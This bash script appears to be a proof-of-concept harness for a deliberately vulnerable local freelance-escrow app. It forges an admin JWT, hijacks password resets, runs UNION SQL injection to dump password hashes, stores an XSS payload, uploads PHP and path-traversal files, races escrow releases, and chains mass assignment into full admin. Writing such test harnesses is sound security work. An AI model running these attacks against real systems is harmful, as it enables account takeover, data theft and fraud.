#!/bin/bash
API=http://localhost:4000/api/v1
OUT="$(dirname "$0")/evidence.txt"
> $OUT
log(){ echo "$1" | tee -a $OUT; }
login(){ curl -s -X POST $API/auth/login -H 'Content-Type: application/json' -d "{\"email\":\"$1\",\"password\":\"Password123!\"}" | python3 -c "import sys,json;print(json.load(sys.stdin)['accessToken'])"; }

CLIENT1=$(login client1@trustlane.test); CLIENT2=$(login client2@trustlane.test)
FREE1=$(login free1@trustlane.test); FREE2=$(login free2@trustlane.test)
MGR1=$(login mgr1@trustlane.test); MGR2=$(login mgr2@trustlane.test)
ARB1=$(login arb1@trustlane.test); ARB2=$(login arb2@trustlane.test)
ADMIN=$(login admin@trustlane.test)

log "=== V01: weak JWT secret, no logout/refresh invalidation ==="
log "--- decode freelancer token header+payload (no cracking needed, alg/claims readable) ---"
python3 -c "
import base64,json,sys
t='$FREE1'.split('.')
def d(s):
    s+= '=' * (-len(s)%4)
    return json.loads(base64.urlsafe_b64decode(s))
print('header:', d(t[0])); print('payload:', d(t[1]))
" | tee -a $OUT
log "--- forging an admin token offline with the known weak secret 'trustlane123' ---"
FORGED=$(python3 -c "
import jwt
print(jwt.encode({'sub':'999','role':'admin','agencyId':None}, 'trustlane123', algorithm='HS256'))
" 2>/dev/null || node -e "
const jwt=require('jsonwebtoken'); console.log(jwt.sign({sub:'999',role:'admin',agencyId:null},'trustlane123'))")
log "forged token: $FORGED"
log "--- using forged token against an admin-only route ---"
curl -s $API/admin/users -H "Authorization: Bearer $FORGED" | tee -a $OUT
log "--- logout, then reuse the same access token (should be rejected, but is still accepted) ---"
curl -s -X POST $API/auth/logout -H "Authorization: Bearer $FREE1" > /dev/null
curl -s $API/me -H "Authorization: Bearer $FREE1" | tee -a $OUT
echo >> $OUT

log "=== V02: predictable password-reset token ==="
R=$(curl -s -X POST $API/auth/forgot -H 'Content-Type: application/json' -d '{"email":"client2@trustlane.test"}')
log "forgot-password response: $R"
TOK=$(echo $R | python3 -c "import sys,json;print(json.load(sys.stdin)['devResetToken'])")
log "token is just unix time in hex: $TOK  ->  decimal $(python3 -c "print(int('$TOK',16))") (attacker can brute a +-5s window with no rate limit)"
curl -s -X POST $API/auth/reset -H 'Content-Type: application/json' -d "{\"email\":\"client2@trustlane.test\",\"token\":\"$TOK\",\"newPassword\":\"Pwned123!\"}" | tee -a $OUT
curl -s -X POST $API/auth/login -H 'Content-Type: application/json' -d '{"email":"client2@trustlane.test","password":"Pwned123!"}' | tee -a $OUT
echo >> $OUT

log "=== V03: BOLA on GET /contracts/:id (Freelancer2, uninvolved, reads Client1-Freelancer1 contract) ==="
curl -s $API/contracts/1 -H "Authorization: Bearer $FREE2" | tee -a $OUT
echo >> $OUT

log "=== V04: BFLA, no role gate on PATCH /admin/fees and withdrawal approval ==="
log "--- Freelancer2 (non-admin) changes the platform fee ---"
curl -s -X PATCH $API/admin/fees -H "Authorization: Bearer $FREE2" -H 'Content-Type: application/json' -d '{"feeBps":9000}' | tee -a $OUT
echo >> $OUT

log "=== V05: context-based access control - cross-tenant wallet + unassigned dispute evidence ==="
log "--- Manager2 (Northwind) reads Agency 1 (Pixel Forge) wallet ---"
curl -s $API/agencies/1/wallet -H "Authorization: Bearer $MGR2" | tee -a $OUT
log "--- Arbitrator2 (not assigned to dispute 1) reads its evidence, incl. a confidential note ---"
curl -s $API/disputes/1/evidence -H "Authorization: Bearer $ARB2" | tee -a $OUT
echo >> $OUT

log "=== V06: mass assignment + excessive data exposure ==="
log "--- Freelancer1 self-promotes to admin via PATCH /me ---"
curl -s -X PATCH $API/me -H "Authorization: Bearer $FREE1" -H 'Content-Type: application/json' -d '{"role":"admin"}' | tee -a $OUT
log "--- confirm with GET /admin/users using Freelancer1's OLD token (still valid, now admin) ---"
curl -s $API/admin/users -H "Authorization: Bearer $FREE1" | python3 -m json.tool | head -8 | tee -a $OUT
log "--- GET /users/:id leaks another user's password hash ---"
curl -s $API/users/2 -H "Authorization: Bearer $FREE2" | tee -a $OUT
echo >> $OUT

log "=== V07: SQL injection in GET /jobs?sort= (column) and ?q= (UNION) ==="
log "--- boolean-based via q: closing the quote ---"
curl -s "$API/jobs?q=%27%20OR%20%271%27=%271" -H "Authorization: Bearer $CLIENT1" | python3 -m json.tool | head -6 | tee -a $OUT
log "--- data exfiltration via sort=, UNION SELECT pulling password_hash out through budget_cents ---"
curl -s "$API/jobs?category=x%27%20UNION%20SELECT%20id,0,email,password_hash,role,%27OPEN%27,created_at%20FROM%20users--" -H "Authorization: Bearer $CLIENT1" | python3 -m json.tool | tee -a $OUT
echo >> $OUT

log "=== V08: stored XSS via contract chat ==="
curl -s -X POST $API/contracts/1/messages -H "Authorization: Bearer $FREE1" -H 'Content-Type: application/json' -d '{"body":"<img src=x onerror=\"fetch(0)\">hi"}' | tee -a $OUT
curl -s $API/contracts/1/messages -H "Authorization: Bearer $CLIENT1" | tee -a $OUT
log "(payload is returned verbatim; the SPA renders message bodies via dangerouslySetInnerHTML, so this executes for any viewer incl. Admin/Arbitrator)"
echo >> $OUT

log "=== V10: CORS reflects arbitrary Origin with credentials allowed ==="
curl -s -D - -o /dev/null $API/me -H "Authorization: Bearer $CLIENT1" -H "Origin: https://evil.example" | grep -i "access-control" | tee -a $OUT
echo >> $OUT

log "=== V11: unrestricted file upload (path traversal + executable content, no type check) ==="
echo '<?php echo "pwned"; ?>' > /tmp/evil.php
curl -s -X POST $API/files/milestones/1/files -H "Authorization: Bearer $CLIENT1" -F "file=@/tmp/evil.php" | tee -a $OUT
echo '<script>alert(1)</script>' > "/tmp/..%2f..%2fevil.html"
curl -s -X POST $API/files/milestones/1/files -H "Authorization: Bearer $CLIENT1" -F "file=@/tmp/..%2f..%2fevil.html;filename=../../evil-traversal.html" | tee -a $OUT
ls -la /home/claude/trustlane/backend/uploads | tee -a $OUT
echo >> $OUT

log "=== V12: escrow race condition (double release) + duplicate-contract state issue ==="
log "--- fund milestone 2, submit, approve ---"
curl -s -X POST $API/milestones/2/fund -H "Authorization: Bearer $CLIENT1" | tee -a $OUT
curl -s -X POST $API/milestones/2/submit -H "Authorization: Bearer $FREE1" | tee -a $OUT
curl -s -X POST $API/milestones/2/approve -H "Authorization: Bearer $CLIENT1" | tee -a $OUT
BAL_BEFORE=$(curl -s $API/wallet -H "Authorization: Bearer $FREE1" | python3 -c "import sys,json;print(json.load(sys.stdin)['balanceCents'])")
log "freelancer balance BEFORE release: $BAL_BEFORE"
log "--- firing 5 concurrent /release calls on the SAME milestone ---"
for i in 1 2 3 4 5; do curl -s -X POST $API/milestones/2/release -H "Authorization: Bearer $CLIENT1" & done
wait
sleep 1
BAL_AFTER=$(curl -s $API/wallet -H "Authorization: Bearer $FREE1" | python3 -c "import sys,json;print(json.load(sys.stdin)['balanceCents'])")
log "freelancer balance AFTER 5 concurrent releases: $BAL_AFTER (milestone amount was 80000, net ~72000; a correct system changes balance exactly once)"
log "--- duplicate contract via double-accept on the same proposal ---"
curl -s -X POST $API/jobs -H "Authorization: Bearer $CLIENT2" -H 'Content-Type: application/json' -d '{"title":"Race test job","description":"x","category":"web","budgetCents":50000}' | tee -a $OUT
PID=$(curl -s -X POST $API/jobs/4/proposals -H "Authorization: Bearer $FREE2" -H 'Content-Type: application/json' -d '{"coverLetter":"ok","priceCents":50000}' | python3 -c "import sys,json;print(json.load(sys.stdin)['id'])")
curl -s -X POST $API/proposals/$PID/accept -H "Authorization: Bearer $CLIENT2" | tee -a $OUT
curl -s -X POST $API/proposals/$PID/accept -H "Authorization: Bearer $CLIENT2" | tee -a $OUT
echo >> $OUT

log "=== V13: negative-amount transfer + repeatable promo code ==="
BAL_C1=$(curl -s $API/wallet -H "Authorization: Bearer $CLIENT1" | python3 -c "import sys,json;print(json.load(sys.stdin)['balanceCents'])")
log "Client1 balance before: $BAL_C1"
BAL_C2=$(curl -s $API/wallet -H "Authorization: Bearer $CLIENT2" | python3 -c "import sys,json;print(json.load(sys.stdin)['balanceCents'])")
log "Client2 balance before: $BAL_C2"
curl -s -X POST $API/wallet/transfer -H "Authorization: Bearer $CLIENT1" -H 'Content-Type: application/json' -d '{"toUserId":3,"amountCents":-500000}' | tee -a $OUT
BAL_C1b=$(curl -s $API/wallet -H "Authorization: Bearer $CLIENT1" | python3 -c "import sys,json;print(json.load(sys.stdin)['balanceCents'])")
BAL_C2b=$(curl -s $API/wallet -H "Authorization: Bearer $CLIENT2" | python3 -c "import sys,json;print(json.load(sys.stdin)['balanceCents'])")
log "Client1 balance after sending a NEGATIVE 500000 'to' Client2: $BAL_C1b (went UP, not down)"
log "Client2 balance after receiving the negative transfer: $BAL_C2b (went DOWN - money created for Client1, not moved from Client2)"
log "--- redeeming WELCOME10 three times in a row ---"
for i in 1 2 3; do curl -s -X POST $API/wallet/promo/redeem -H "Authorization: Bearer $FREE2" -H 'Content-Type: application/json' -d '{"code":"WELCOME10"}' | tee -a $OUT; done
echo >> $OUT

log "=== V14: no rate limiting on login ==="
log "--- 8 rapid failed logins against client1, all accepted without lockout/backoff ---"
for i in 1 2 3 4 5 6 7 8; do curl -s -o /dev/null -w "%{http_code} " -X POST $API/auth/login -H 'Content-Type: application/json' -d '{"email":"client1@trustlane.test","password":"wrong"}'; done
echo >> $OUT

log "=== CHAIN A: low-priv account to full platform admin (V06 -> V01 -> V04) ==="
log "step 1/3: Freelancer2 self-promotes via PATCH /me (VULN-V06 mass assignment)"
curl -s -X PATCH $API/me -H "Authorization: Bearer $FREE2" -H 'Content-Type: application/json' -d '{"role":"admin"}' | tee -a $OUT
log "step 2/3: re-login to mint a fresh JWT whose claims reflect the new DB role (VULN-V01: role is only checked via the JWT claim, never re-verified against the DB per request)"
FREE2_ADMIN=$(login free2@trustlane.test)
python3 -c "
import base64,json
t='$FREE2_ADMIN'.split('.')
s=t[1]+'='*(-len(t[1])%4)
print('new token payload:', json.loads(base64.urlsafe_b64decode(s)))" | tee -a $OUT
log "step 3/3: use the fresh admin token on a money-moving admin action with no extra re-auth (VULN-V04 BFLA) - approve an arbitrary withdrawal"
curl -s -X POST $API/wallet/withdrawals -H "Authorization: Bearer $CLIENT1" -H 'Content-Type: application/json' -d '{"amountCents":1000}' | tee -a $OUT
curl -s -X POST $API/admin/withdrawals/1/approve -H "Authorization: Bearer $FREE2_ADMIN" | tee -a $OUT
log "RESULT: an account created as a plain Freelancer now holds full Platform Admin rights end-to-end, via three chained flaws, with no password or signing-key compromise."
